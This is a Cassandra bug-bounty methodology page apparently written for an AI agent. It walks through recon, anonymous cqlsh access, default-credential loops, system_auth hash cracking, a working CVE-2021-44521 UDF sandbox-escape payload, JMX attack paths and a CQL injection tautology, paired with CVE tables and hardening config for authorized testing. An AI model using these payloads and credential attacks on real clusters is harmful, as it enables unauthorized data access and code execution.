---
technology: "Cassandra"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: "1.1"
source: "corpus-SILENT after strict re-gate (0 writeups — 4 estimated matches were substring noise, adjudication in internal coverage ledger) + upstream-verified (cassandra.apache.org cassandra.yaml reference 3.11, JFrog XRAY-197962 / CVE-2021-44521) + rewritten from HackTricks (src/network-services-pentesting/cassandra.md), CC BY-NC 4.0, accessed 2026-11-13 (external-discovery strings, 2.x schema fallback, Thrift timeline — re-verified against the 3.11 cassandra.yaml reference); 2026-12-02 enrichment to the FastAPI standard verified against the Apache Cassandra security advisories page (security.apache.org/projects/cassandra), the current cassandra.yaml reference, and the JFrog CVE-2021-44521 advisory"
provenance: "hybrid: corpus-grounded (5 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; FastAPI-standard enrichment 2026-12-02 (triage table, deepened phases, CQLi/config code pairs, verified CVE quick table weighted to 2025–2026 advisories, coverage closeout, References) grounded in Apache Cassandra security advisories + cassandra.yaml reference + JFrog advisory; credit in source line"
last-refresh: "2026-12-02"
---

# Cassandra bug-bounty methodology

Companion overview: [[cassandra]].

Scope note: no observed engagement actually attacks Cassandra — every page here is derived from upstream documentation and verified advisories, flagged as upstream-history context rather than engagement-grounded patterns. Treat commands as verified-against-docs, not as observed-in-the-wild.

Audience: operators under written authorization. Everything below is single-connection, low-volume, read-biased. Cassandra is a production data store: the posture is "look, prove, leave," never "mutate to demonstrate."

## Where the money is (triage priority)

Work these top-down on a fresh target. The first three are the overwhelming majority of real Cassandra findings; everything below them is conditional on a non-default config you must prove before claiming.

| Priority | Class | Typical Cassandra shape | Typical severity |
|---|---|---|---|
| 1 | Anonymous full-cluster access (`AllowAllAuthenticator`) | 9042 reachable, `cqlsh` connects with no `-u/-p`, no auth handshake | Critical |
| 2 | Secrets in application keyspaces | password hashes, tokens, PII in app columns, readable the moment you are in | High–Critical |
| 3 | Default / unrotated credentials | `cassandra`/`cassandra` bootstrap superuser under `PasswordAuthenticator`, never rotated | High–Critical |
| 4 | UDF sandbox escape → RCE (CVE-2021-44521) | scripted UDFs on **and** UDF threads off, plus function-create rights | Critical (conditional) |
| 5 | Authorization escalation | a `MODIFY ON ALL KEYSPACES` role → superuser (CVE-2025-23015/26467); a DC/CIDR-restricted role edits its own perms (CVE-2025-24860) | High |
| 6 | `system_auth` hash exposure | readable `system_auth.roles` → offline bcrypt crack | Medium–High |
| 7 | JMX unauth / credential theft (7199) | no-auth JMX → MBean code exec; FQL/audit + JMX → command exec (CVE-2023-30601); RMI MITM steals JMX creds (CVE-2024-27137) | High |
| 8 | CQL injection via app tier | string-concatenated CQL, `ALLOW FILTERING` abuse, WHERE-clause tautologies | Medium–High |
| 9 | Inter-node plaintext (7000) | unencrypted replication/gossip readable from an on-path position | Low–Medium |
| 10 | Info disclosure | local `cqlsh_history` creds in cleartext (CVE-2026-27315), verbose errors | Low |

Phases 0–2 get you in and map the cluster; Phases 3–5 are where the payouts are; Phase 6 is reporting. A SILENT corpus means none of this is observed-in-the-wild — the ranking is derived from the default posture and the verified advisory set, not from engagement frequency.

## Scope and noise discipline (what NOT to do at volume)

Cassandra punishes volume harder than a stateless web API, and most of its high-value actions are state-changing. Before you touch anything:

- **Never `DROP`, `TRUNCATE`, `DELETE`, `ALTER`, or `UPDATE`** to "demonstrate" write access. A single row inserted into a throwaway keyspace you created, then dropped, is the most a write-access PoC ever needs — and only with explicit authorization.
- **`LIMIT` every `SELECT`.** A `SELECT *` without a limit on a wide table can pull millions of partitions and page the whole cluster into a stall. `LIMIT 100` proves readability just as well.
- **No brute force at scale.** No mainstream tool speaks the CQL native protocol (hydra/medusa have no Cassandra module), so credential testing is scripted `cqlsh` loops — naturally slow; keep it to a handful of well-chosen pairs, not a wordlist run. Repeated failed auth also pollutes logs and, on 2025+ builds, repeated `ALTER ROLE` password churn is itself a DoS (CVE-2026-32588).
- **UDF payloads run `id`/`hostname` only.** Prove code execution with a benign command; never drop a persistent function, never run a destructive or outbound command from the daemon.
- **JMX MBean invocation is state-changing** — treat any `jmx_mlet`/MBean-write step as gated, the same as an exploit.
- **Leave gossip alone on live rings.** Inter-node (7000) poisoning research is fragile and can destabilise replication — passive observation only unless a lab is in scope.

## Phase 0 — Recon

```
9042/tcp open  cassandra
7000/tcp open  cassandra-ingress   (inter-node; targets in themselves only for gossip poisoning)
7199/tcp open  jmx (no banner)     (JMX — check separately, Phase 5)
nmap -sV -p 9042,7199,7000,9160 198.51.100.x
```

9160 = legacy Thrift RPC (removed in 4.0; its presence alone dates the cluster pre-4.0). 9042 fingerprinting: the native protocol handshake (an `OPTIONS` frame) makes drivers identify the version; nmap's `cassandra-info` NSE script (Thrift-era, aimed at 9160) pulls cluster name and server version on old clusters.

Expected `-sV` output on an exposed node is a `9042/tcp open cassandra` line (sometimes `unknown` with a binary fingerprint — the native protocol does not emit a plaintext banner). Decision point:

- **9042 open, no 9160** → modern node (≥4.0). Go straight to Phase 1 (anonymous cqlsh).
- **9160 and/or 7199 open** → pre-4.0 or an operator who re-enabled deprecated listeners; keep the Thrift-era NSE and the JMX path (Phase 5) in play.
- **Only 7000/7199 reachable, 9042 filtered** → you are on the ring/host network but not a client; JMX (Phase 5) is often the softer target than CQL here.

Evidence to capture: the `nmap -sV` line verbatim (open ports + service/version guess), and the native-protocol error string a raw version probe returns (`Invalid or unsupported protocol version` — see the external-discovery supplement). These are your fingerprint baseline; everything later diffs against them.

## Phase 1 — The anonymous walk-in (AllowAllAuthenticator)

Default `authenticator: AllowAllAuthenticator` performs no checks. Try a credential-less shell before anything else:

```bash
cqlsh 198.51.100.x 9042                # no -u/-p = anonymous if auth is off
cqlsh 198.51.100.x --no-color          # script-friendly
```

Expected outputs, and the decision each drives:

```
# anonymous success — AllowAllAuthenticator confirmed
Connected to <cluster> at 198.51.100.x:9042
[cqlsh 6.x | Cassandra 4.x | CQL spec 3.4.x | Native protocol v5]
cqlsh>

# auth is on — the gate is up
Connection error: ('Unable to connect to any servers',
  {'198.51.100.x': AuthenticationFailed('Remote end requires authentication')})
```

Decision: a clean `cqlsh>` prompt with no auth error = full cluster access — this is the finding; proceed to Phase 2 to size the blast radius, and stop looking for a "bigger" bug, because anonymous superuser on a data store already is one. If `requires authentication` appears → Phase 3 (default creds, then a short scripted loop).

The banner line is itself evidence: it leaks `cqlsh` version, Cassandra `release_version`, CQL spec, and native-protocol version in one string — capture it. The `AllowAllAuthorizer` pairing is implied by `AllowAllAuthenticator` (the reference config requires the two together), so an anonymous session is also an unrestricted-authorization session.

Evidence to capture: the full connection banner, a timestamped screenshot of the `cqlsh>` prompt reached with no credentials, and the exact command line (`cqlsh 198.51.100.x 9042`) showing no `-u/-p`. Do not run anything destructive to "confirm" — the clean prompt is the proof.

## Phase 2 — Enumeration once inside (works for any access level)

```sql
DESCRIBE KEYSPACES;                          -- or SELECT keyspace_name FROM system_schema.keyspaces;
SELECT keyspace_name, table_name FROM system_schema.tables;
SELECT keyspace_name, table_name, column_name, type FROM system_schema.columns;
SELECT cluster_name, release_version FROM system.local;
SELECT peer, data_center, rack, release_version FROM system.peers;
```

Then walk application keyspaces for the usual loot columns:

```sql
SELECT * FROM app.users LIMIT 100;           -- password/token/user columns
SELECT * FROM system_auth.roles;             -- if readable: hashed creds + roles (auth deployments)
```

Note `system.local`'s `release_version` gates the CVE checks (Phase 4 and the quick table below). Sensitive data in wide-column stores hides in *clustering* columns and collections — `SELECT *` with `LIMIT` beats guessing column names.

Decision point once the schema is mapped: cross-reference `release_version` against the CVE quick table. A `3.11.x < 3.11.12` or `4.0.x < 4.0.2` node with scripted UDFs is a Phase 4 candidate; a `≤ 4.0.19 / ≤ 4.1.10 / ≤ 5.0.6` node is exposed to the 2026 authenticated-DoS row; a `4.0.2–4.0.14 / 4.1.0–4.1.7` node is a Phase 5 JMX-credential candidate. Record which rows the version opens before touching any of them.

Evidence to capture per keyspace: the `DESCRIBE KEYSPACES` output, the `system_schema.tables`/`columns` listing (the cluster's full data map), the `release_version`, and — for any loot table — a single `LIMIT`-bounded `SELECT` showing the *column names and types* that hold secrets, with values redacted to the minimum needed to prove the field exists. Never page an entire table to prove it is readable; one bounded row does it.

## Phase 3 — Authentication attacks (when the gate is up)

- Bootstrap superuser first: `cqlsh -u cassandra -p cassandra 198.51.100.x` — PasswordAuthenticator ships `cassandra/cassandra` and it is routinely never rotated.
- Common operator creds next: `cassandra`, `admin`, service names as user+pass pairs. No mainstream brute-force tool speaks the CQL native protocol natively (hydra's module list has no cassandra) — loop `cqlsh -u <user> -p <pass>` attempts from a script, watching for the auth-failure vs connection-success distinction.
- Hash extraction: with any authenticated read of `system_auth.roles` (default replication = single node! the keyspace is deliberately under-replicated), pull `salted_hash` values for offline cracking (bcrypt format).

```sql
SELECT role, salted_hash, is_superuser, can_login FROM system_auth.roles;
-- salted_hash is bcrypt ($2a$...): hashcat -m 3200, john --format=bcrypt
```

Decision: the `requires authentication` wall does not mean "done." Three authenticated-but-low-privilege escalations turn any valid login into a bigger finding, each gated on a config you can confirm from the role/authorizer in use:

- **`MODIFY ON ALL KEYSPACES` → superuser** (CVE-2025-23015, and the 4.0.16 regression CVE-2025-26467). A role granted blanket MODIFY can perform an unsafe action on a system resource and escalate. Check your effective grants with `LIST ALL PERMISSIONS OF <role>;` — a MODIFY-on-all-keyspaces row on an unpatched version (pre 3.0.32 / 3.11.19 / 4.0.17 / 4.1.8 / 5.0.3) is the precondition.
- **DC/CIDR-restricted role edits its own permissions** (CVE-2025-24860) when `CassandraNetworkAuthorizer` or `CassandraCIDRAuthorizer` is configured: a role limited to one datacenter can issue DCL (`GRANT`/`REVOKE`) against itself. Fixed 4.0.16 / 4.1.8 / 5.0.3.
- **mTLS identity binding** (CVE-2026-27314, 5.0 only): under `MutualTlsAuthenticator`, a role with just `CREATE` can `ADD IDENTITY` to bind its own certificate to any role including a superuser. Fixed 5.0.7.

These are escalations to *prove, not exploit*: demonstrate the precondition (the grant, the authorizer, the version) and stop at the single statement that shows the boundary moves — do not actually promote yourself to superuser on a production cluster beyond what the PoC requires, and revert anything you change.

Evidence to capture: the failed-anonymous banner (proving the gate exists), the exact credential pair that succeeded (for default-cred findings), `LIST ALL PERMISSIONS OF <role>;` output, and the `release_version` that places the cluster inside an escalation CVE's affected range. For hash exposure, capture the `role`/`salted_hash` columns (hashes redacted in the report) plus the fact that `system_auth` was readable by the role you used.

## Phase 4 — CVE-2021-44521: UDF sandbox escape → RCE (verified upstream)

JFrog XRAY-197962 / CVE-2021-44521 — "Insufficient sandboxing of user-defined functions". Affected/fixed per the advisory: 3.0.0-alpha1–3.0.25 (fixed 3.0.26); 3.1–3.11.11 (fixed 3.11.12); 4.0-alpha1–4.0.1 (fixed 4.0.2). Preconditions (non-default config — verify all three before attempting):

```
enable_user_defined_functions: true
enable_scripted_user_defined_functions: true
enable_user_defined_functions_threads: false
```

Any *authenticated* user with function-create rights then escapes the Nashorn sandbox with a single CQL statement (shape from the JFrog advisory — adapt the executed command):

```sql
CREATE OR REPLACE FUNCTION x.escape_system(name text)
  RETURNS NULL ON NULL INPUT RETURNS text LANGUAGE javascript AS $$
    var System = Java.type("java.lang.System");
    System.setSecurityManager(null);
    this.engine.factory.scriptEngine.eval('java.lang.Runtime.getRuntime().exec("id")');
    name $$;
```

If the security manager is null after the UDF thread trick, OS commands run as the Cassandra daemon user. Expect the default config (UDFs off / threads on) to block this on hardened clusters — report as conditional.

**Version gating — check before you reach for this.** Scripted (JavaScript/Nashorn) UDFs are the whole attack surface, and that surface is shrinking:

- The three config keys above are the **3.0–4.0 names**. Cassandra 4.1 renamed them to the `_enabled` suffix convention (`user_defined_functions_enabled`, `scripted_user_defined_functions_enabled`, `user_defined_functions_threads_enabled`) — same semantics, different spelling; grep the running version's `cassandra.yaml` for whichever form applies.
- JavaScript UDFs were **deprecated in 4.1** and **removed in 5.0** (CASSANDRA-18252). On a 5.0+ node, enabling `scripted_user_defined_functions_enabled` throws a `ConfigurationException` at startup — the Nashorn engine is gone, so CVE-2021-44521 is **not reachable** on 5.0+. Confirm `release_version < 5.0` before attempting the payload.
- Fixed releases regardless of config: **3.0.26 / 3.11.12 / 4.0.2**. A node at or above these for its series is patched even with the unsafe trio set.

Decision tree: `release_version ≥ 5.0` → scripted UDFs removed, skip. `release_version` at/above the series fix → patched, skip. Otherwise, confirm all three config flags (the yaml, or a `CREATE FUNCTION ... LANGUAGE javascript` that is accepted rather than rejected), confirm your role has `CREATE FUNCTION` permission, then run the benign-command PoC (`id`), capture output, and remove the function.

Evidence to capture: the `release_version`, the three config-flag values (or the accepted vs rejected `CREATE FUNCTION` probe that proves scripting is on), the single UDF statement, and the command output (`uid=…(cassandra)`) proving execution context — then the `DROP FUNCTION` that cleaned up. Report as conditional-on-config, not as a default-posture RCE.

## Phase 5 — Adjacent surfaces

- **JMX 7199**: default deployment binds JMX to localhost only (`LOCAL_JMX=yes` in `cassandra-env.sh`); operators who need remote management set `LOCAL_JMX=no`, and the common mistake is doing so without enabling `com.sun.management.jmxremote.authenticate`. Unauthenticated remote JMX → metasploit's `jmx_mlet_server`-style MBean attacks (or jmxcmd/jconsole tooling) turn JMX write into code execution as the Cassandra user. Two verified advisories sit on this surface:
  - **CVE-2023-30601**: on 4.0.0–4.0.9 / 4.1.0–4.1.1, enabling full-query-logging (FQL) or audit logging lets any role with nodetool/JMX access run **arbitrary commands as the daemon user** via the log-archive command. Fixed 4.0.10 / 4.1.2; the hardening flag is `allow_nodetool_archive_command: false`.
  - **CVE-2024-27137**: on 4.0.2–4.0.14 / 4.1.0–4.1.7 / 5.0-beta1–5.0.2 running Java 11, a **local** attacker manipulates the RMI registry to MITM the JMX handshake and capture the JMX username/password (unrestricted deserialization of credentials). It is a recurrence of CVE-2020-13946 under post-JDK-10 options. Fixed 4.0.15 / 4.1.8 / 5.0.3. This is credential theft, not direct RCE — but the stolen creds feed straight back into the MBean path above.
  Check `cassandra-env.sh` for `LOCAL_JMX`, the `jmxremote.authenticate` flag, and the version against both rows. Evidence: an unauthenticated `jconsole`/`jmxterm` connection screenshot, or the version + config placing it in a CVE range; gate any MBean *write* as a state-changing action.
- **Inter-node 7000**: default internode encryption is off — on-path positions can read replication traffic; gossip poisoning research exists but is fragile, keep it last. Evidence here is a passive capture (tcpdump on an authorized segment) showing cleartext CQL/replication payloads — observation, not injection.
- **CQL injection**: where an app builds CQL by string concatenation, part of the SQL-injection grammar transfers — WHERE-clause tautologies and `ALLOW FILTERING` abuse to widen a result set. Know the limits honestly: CQL has **no stacked queries, no `UNION`, no subqueries, no comment-to-EOF in the same way**, so the classic "`;DROP`" and UNION-extraction payloads do not apply. The realistic impact is authorization bypass and over-reading within a table, not arbitrary schema access. Prefer this when only the app tier is reachable and 9042 is bound properly.

```python
# VULNERABLE — user input concatenated into CQL; `ALLOW FILTERING` opens the table
rows = session.execute(
    f"SELECT * FROM app.users WHERE email = '{email}' ALLOW FILTERING")
# email = "x' OR email > '" turns the equality into a range that returns every row

# SECURE — bound parameters via a prepared statement; the value can never be structure
stmt = session.prepare("SELECT * FROM app.users WHERE email = ?")
rows = session.execute(stmt, [email])
```

Test by sending a value that changes the *shape* of the result set (a tautology that returns more rows than your own account should see) and diffing against the baseline response — a larger result set, or another tenant's row appearing, is the finding. A CQL syntax error echoed to the client (`SyntaxException`) is a weaker but still reportable signal that concatenation is in play.

## Phase 6 — Reporting

Rank: anonymous full-keyspace access > UDF RCE (CVE-2021-44521) > default/weak creds > authorization escalation (CVE-2025-23015/26467/24860) > system_auth hash exposure > JMX unauth / credential theft > CQLi via app > inter-node plaintext. Recommend PasswordAuthenticator + CassandraAuthorizer, rotated (and the bootstrap `cassandra` account deleted) credentials, `system_auth` replication factor raised, UDF scripting left disabled, JMX bound local or authenticated, 9042 firewalled from anything that is not an app tier, and the cluster patched to the current series release.

Structure every finding impact-first: title names the concrete consequence ("Unauthenticated CQL access to all keyspaces on 198.51.100.x:9042, including `app.users` password hashes"), then preconditions (what access you started from — usually "network reachability to 9042, no credentials"), then a copy-pasteable PoC that is one command per step with expected-vs-actual output, then redacted evidence (banner, bounded `SELECT`, screenshot), then a Cassandra-specific remediation paragraph pointing at the config pattern below. Never exfiltrate more than the proof needs; drop any test keyspace/function/role you created.

### Code pairs — the hardening config to cite in remediation

```yaml
# EXPOSED — the shipped default: every client is superuser, no password prompt
authenticator: AllowAllAuthenticator
authorizer: AllowAllAuthorizer
# rpc_address: 0.0.0.0 in most container/k8s deployments → 9042 internet-facing

# HARDENED — authentication and authorization on, boundary enforced
authenticator: PasswordAuthenticator      # hashes in system_auth.roles
authorizer: CassandraAuthorizer           # per-role grants enforced
role_manager: CassandraRoleManager        # required with PasswordAuthenticator
# + raise system_auth replication_factor above 1 (default single-node is fragile)
# + rotate, then DROP, the bootstrap cassandra/cassandra superuser
# + scripted_user_defined_functions_enabled: false (and prefer 5.0+, where it is gone)
# + LOCAL_JMX=yes, or JMX auth + TLS if remote management is required
# + firewall 9042 to the app tier only; enable client_encryption + internode_encryption
```

## CVE quick table (verified)

Weighted to current advisories — the 2025–2026 rows are where a modern, "patched-looking" cluster still fails. Versions and fixes are from the Apache Cassandra security advisories page; match each against the `release_version` from Phase 2 before claiming it.

| Affected | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| 4.0–4.0.19, 4.1–4.1.10, 5.0–5.0.6 | CVE-2026-32588 | Authenticated DoS: repeated `ALTER ROLE` password changes drive expensive hashing and raise query latency cluster-wide — any authenticated role | 4.0.20 / 4.1.11 / 5.0.7 |
| 4.0–4.0.19 | CVE-2026-27315 | `cqlsh` stores password-bearing commands in cleartext in `~/.cassandra/cqlsh_history` — local credential disclosure | 4.0.20 |
| 5.0–5.0.6 | CVE-2026-27314 | `MutualTlsAuthenticator`: a role with only `CREATE` binds its own cert identity to any role (incl. superuser) via `ADD IDENTITY` | 5.0.7 |
| 3.0–3.0.30, 3.11–3.11.17, 4.0–4.0.16, 4.1–4.1.7, 5.0–5.0.2 | CVE-2025-23015 | A role with `MODIFY ON ALL KEYSPACES` escalates to superuser via an unsafe action on a system resource | 3.0.32 / 3.11.19 / 4.0.17 / 4.1.8 / 5.0.3 |
| 4.0.16 only | CVE-2025-26467 | Same escalation, re-opened on 4.0.16 where the CVE-2025-23015 fix was misapplied | 4.0.17 |
| 4.0–4.0.15, 4.1–4.1.7, 5.0–5.0.2 | CVE-2025-24860 | `CassandraNetworkAuthorizer`/`CassandraCIDRAuthorizer`: a DC/CIDR-restricted role updates its own permissions via DCL | 4.0.16 / 4.1.8 / 5.0.3 |
| 4.0.2–4.0.14, 4.1.0–4.1.7, 5.0-beta1–5.0.2 | CVE-2024-27137 | JMX credential deserialization: a local attacker MITMs the RMI registry and captures JMX user/pass (Java 11; recurrence of CVE-2020-13946) | 4.0.15 / 4.1.8 / 5.0.3 |
| 4.0.0–4.0.9, 4.1.0–4.1.1 | CVE-2023-30601 | With FQL or audit logging enabled, a role with nodetool/JMX access runs arbitrary commands as the daemon user | 4.0.10 / 4.1.2 |
| 3.0.0–4.x with scripted UDFs (not default; removed in 5.0) | CVE-2021-44521 | Scripted-UDF Nashorn sandbox escape → RCE under the non-default UDF trio (Phase 4) | 3.0.26 / 3.11.12 / 4.0.2 |

Older context, one line: CVE-2020-13946 (pre-2024 JMX RMI rebinding) is the ancestor of CVE-2024-27137 and is only relevant as the "same bug, pre-JDK-10 options" note.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Each row is a claim you tried to *disprove*; "rejected" is what proving the cluster secure actually looks like. Record the method, the output, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| 9042 answers an anonymous CQL session | every connection without `-u/-p` returns `requires authentication` |
| Default/bootstrap creds still work | `cassandra`/`cassandra` and the short operator-cred list all fail |
| A readable role reaches another role's data | authorization denies cross-keyspace `SELECT`; no `MODIFY ON ALL KEYSPACES` role exists on an unpatched version (CVE-2025-23015) |
| `system_auth` hashes are offline-crackable | `system_auth.roles` is unreadable to the role, or the bcrypt hashes resist the wordlist |
| An authenticated role reaches OS command execution | scripted UDFs disabled or `release_version ≥ 5.0`, **and** JMX authenticated/local, **and** FQL/audit logging gated (CVE-2023-30601) |
| JMX 7199 is reachable without authentication | `LOCAL_JMX=yes` or JMX auth enforced; the port is firewalled from your position |
| An app builds CQL an injected value can restructure | all CQL is parameterized; no user input reaches `ALLOW FILTERING` or a concatenated WHERE clause |
| Replication/secrets cross the wire readable | internode and client encryption are on for every segment you can observe |

The claims you usually cannot close from outside: internode plaintext when you have no on-path position, and the local-only JMX-credential theft (CVE-2024-27137). Name those as deployment requirements on the operator, not as properties you verified.

## Tool map (prose)

cqlsh (ships with Cassandra, or pip-installable standalone client) for everything CQL; nmap NSE cassandra-info for banner/cluster fingerprint; scripted cqlsh loops for cred testing (no mainstream brute tool speaks CQL natively); a Nashorn/JS-capable CQL session for the UDF payload; jmxcmd or jconsole for JMX checks; hashcat/john for system_auth hashes. The tools vault holds per-tool reference notes.

## Supplement (2026-11-13): external discovery and legacy-cluster quirks

Rewritten from HackTricks (src/network-services-pentesting/cassandra.md), CC BY-NC 4.0, accessed 2026-11-13; version gates re-verified against the Cassandra 3.11 cassandra.yaml reference before writing.

- **Internet-facing discovery without a banner**: Shodan strings that key off protocol behavior — `port:9042 "Invalid or unsupported protocol version"` (the error string an exposed native-transport node returns to a version probe) and `port:9160 Cluster` for Thrift-era leftovers.
- **The precise 9160 timeline**: `start_rpc` (the Thrift listener switch) defaults to **false** in 3.11 per the reference cassandra.yaml, and the Thrift server is gone entirely in 4.0. A reachable 9160 therefore means a pre-3.11 node or an operator who deliberately re-enabled a deprecated listener — both worth extra attention.
- **2.x schema-table fallback**: on Cassandra 2.x the cluster schema lives in `system.*` tables (`system.schema_keyspaces`, `system.tables`); the `system_schema` keyspace is the 3.0+ form. If `system_schema.*` queries error against an ancient banner, retry the old names before concluding the role lacks access.
- **Extra `system.local` fingerprint columns**: `partitioner` (e.g. Murmur3Partitioner), `native_protocol_version`, and `thrift_version` disambiguate clusters whose `release_version` alone is inconclusive.

(HackTricks' remaining content — the AllowAllAuthenticator default posture, the cassandra-info NSE being Thrift/9160-era, the standalone pip-installable cqlsh, and the brute-force placement — was already covered in Phases 0-3 above.)

## References

Primary sources consulted for the 2026-12-02 enrichment; every CVE row and version gate above was checked against these.

- Apache Cassandra security advisories (authoritative CVE list, version ranges, fixes) — https://security.apache.org/projects/cassandra/
- cassandra.yaml reference (defaults: `AllowAllAuthenticator`/`AllowAllAuthorizer`, `PasswordAuthenticator` + `CassandraRoleManager`) — https://cassandra.apache.org/doc/latest/cassandra/managing/configuration/cass_yaml_file.html
- Cassandra operating/security docs (authenticator/authorizer pairing) — https://cassandra.apache.org/doc/4.0/cassandra/operating/security.html
- Cassandra CQL functions docs — JavaScript UDF deprecation (4.1) and removal path — https://cassandra.apache.org/doc/4.1/cassandra/cql/functions.html
- CASSANDRA-17280 (consensus to deprecate JavaScript UDFs in 4.1 and remove in the next major; removal tracked under CASSANDRA-18252) — https://issues.apache.org/jira/browse/CASSANDRA-17280
- JFrog advisory, CVE-2021-44521 UDF RCE (preconditions, Nashorn escape, fixes 3.0.26/3.11.12/4.0.2) — https://jfrog.com/blog/cve-2021-44521-exploiting-apache-cassandra-user-defined-functions-for-remote-code-execution
- NVD, CVE-2021-44521 — https://nvd.nist.gov/vuln/detail/CVE-2021-44521
- NVD, CVE-2024-27137 (JMX credential deserialization) — https://nvd.nist.gov/vuln/detail/CVE-2024-27137
- Instaclustr security advisory, CVE-2025-23015 / CVE-2025-24860 / CVE-2024-27137 — https://www.instaclustr.com/support/documentation/announcements/apache-cassandra/security-advisory-for-apache-cassandra-vulnerabilities-cve-2025-23015-cve-2025-24860-and-cve-2024-27137/
- NVD, CVE-2025-26467 (4.0.16 escalation regression) — https://nvd.nist.gov/vuln/detail/CVE-2025-26467
